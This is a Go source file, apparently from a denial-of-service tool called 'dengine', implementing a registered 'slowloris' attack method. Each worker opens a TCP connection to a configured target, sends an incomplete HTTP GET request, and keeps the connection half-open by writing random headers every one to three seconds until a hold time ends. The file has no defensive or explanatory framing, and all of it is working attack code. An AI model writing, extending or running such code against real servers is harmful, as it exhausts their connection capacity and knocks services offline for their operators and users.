package methods

import (
	"fmt"
	"net"
	"sync"
	"time"

	"dengine/internal/engine"
	"dengine/internal/netutil"
)

func init() {
	engine.Register("slowloris", false, func() engine.Attacker { return &Slowloris{} })
}

// Slowloris holds many half-open HTTP connections open by trickling headers.
type Slowloris struct {
	addr    string
	hostHdr string
	hold    time.Duration
	timeout time.Duration

	mu     sync.Mutex
	conns  map[int]net.Conn
	closed bool
}

func (s *Slowloris) Setup(cfg *engine.Config) error {
	s.addr = netutil.JoinHostPort(cfg.Target, cfg.Port)
	s.hostHdr = cfg.Target
	if cfg.Port != 80 {
		s.hostHdr = netutil.JoinHostPort(cfg.Target, cfg.Port)
	}
	holdSec := clampInt(cfg.IntOpt("hold", 15), 1, 3600)
	s.hold = time.Duration(holdSec) * time.Second
	s.timeout = time.Duration(clampInt(cfg.IntOpt("timeout_ms", 5000), 50, 60000)) * time.Millisecond
	s.conns = make(map[int]net.Conn)
	return nil
}

func (s *Slowloris) isClosed() bool {
	s.mu.Lock()
	defer s.mu.Unlock()
	return s.closed
}

func (s *Slowloris) Strike(wid int) (int, error) {
	c, err := net.DialTimeout("tcp", s.addr, s.timeout)
	if err != nil {
		return 0, err
	}

	s.mu.Lock()
	if s.closed {
		s.mu.Unlock()
		_ = c.Close()
		return 0, net.ErrClosed
	}
	if old := s.conns[wid]; old != nil {
		_ = old.Close()
	}
	s.conns[wid] = c
	s.mu.Unlock()

	defer func() {
		s.mu.Lock()
		if s.conns[wid] == c {
			s.conns[wid] = nil
		}
		s.mu.Unlock()
		_ = c.Close()
	}()

	partial := fmt.Sprintf("GET /%s HTTP/1.1\r\nHost: %s\r\nUser-Agent: %s\r\nAccept: */*\r\n",
		netutil.RandString(5), s.hostHdr, netutil.RandString(10))
	_ = c.SetWriteDeadline(time.Now().Add(s.timeout))
	n, err := c.Write([]byte(partial))
	if err != nil {
		return 0, err
	}
	sent := n

	deadline := time.Now().Add(s.hold)
	for time.Now().Before(deadline) {
		if !sleepUnlessClosed(c, 200*time.Millisecond, &s.mu, &s.closed) {
			break
		}
		if !time.Now().Before(deadline) {
			break
		}
		line := fmt.Sprintf("X-%s: %s\r\n", netutil.RandString(4), netutil.RandString(12))
		_ = c.SetWriteDeadline(time.Now().Add(s.timeout))
		n, err := c.Write([]byte(line))
		if err != nil {
			// A dropped connection is expected for slowloris; not an error.
			return sent, nil
		}
		sent += n

		// Sleep 1-3 seconds in small interruptible slices before the next header.
		pause := time.Duration(1000+netutil.RandBigInt(2000)) * time.Millisecond
		if !sleepUnlessClosed(c, pause, &s.mu, &s.closed) {
			break
		}
	}
	return sent, nil
}

// sleepUnlessClosed waits for d or until the attack is closed.
func sleepUnlessClosed(_ net.Conn, d time.Duration, mu *sync.Mutex, closed *bool) bool {
	step := 100 * time.Millisecond
	deadline := time.Now().Add(d)
	for {
		mu.Lock()
		stop := *closed
		mu.Unlock()
		if stop {
			return false
		}
		if !time.Now().Before(deadline) {
			return true
		}
		time.Sleep(step)
	}
}

func (s *Slowloris) Close() {
	s.mu.Lock()
	if s.closed {
		s.mu.Unlock()
		return
	}
	s.closed = true
	conns := make([]net.Conn, 0, len(s.conns))
	for _, c := range s.conns {
		if c != nil {
			conns = append(conns, c)
		}
	}
	s.conns = nil
	s.mu.Unlock()
	for _, c := range conns {
		_ = c.Close()
	}
}
